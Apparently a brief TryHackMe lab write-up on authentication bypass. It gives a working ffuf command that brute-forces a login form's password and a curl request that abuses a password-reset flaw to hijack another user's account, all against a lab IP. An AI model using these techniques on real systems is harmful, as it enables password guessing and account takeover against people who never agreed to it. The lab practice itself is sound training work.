
## task 3

> ffuf -w /usr/share/wordlists/SecLists/Passwords/Common-Credentials/10-million-password-list-top-100.txt -X POST -d "username=steve&password=FUZZ" -H "Content-Type: application/x-www-form-urlencoded" -u http://10.10.212.112/customers/login -fc 200


Since there are only three usernames I change the username (w1) to Steve and password (W2) to FUZZ in order to hack the password

## Task 4

We are now going to find a bug in the code to avoid the authentication process


1. first we register an account on acmeitsupport.thm
2. then we use this account to log in to steves account:

user@tryhackme:~$ curl 'http://10.10.212.112/customers/reset?email=robert@acmeitsupport.thm' -H 'Content-Type: application/x-www-form-urlencoded' -d 'username=robert&email=test@customer.acmeitsupport.thm'

3. We receive a reset email and click on the link
4. Now we are logged in as Roberts and the flag in support tickets can be seen

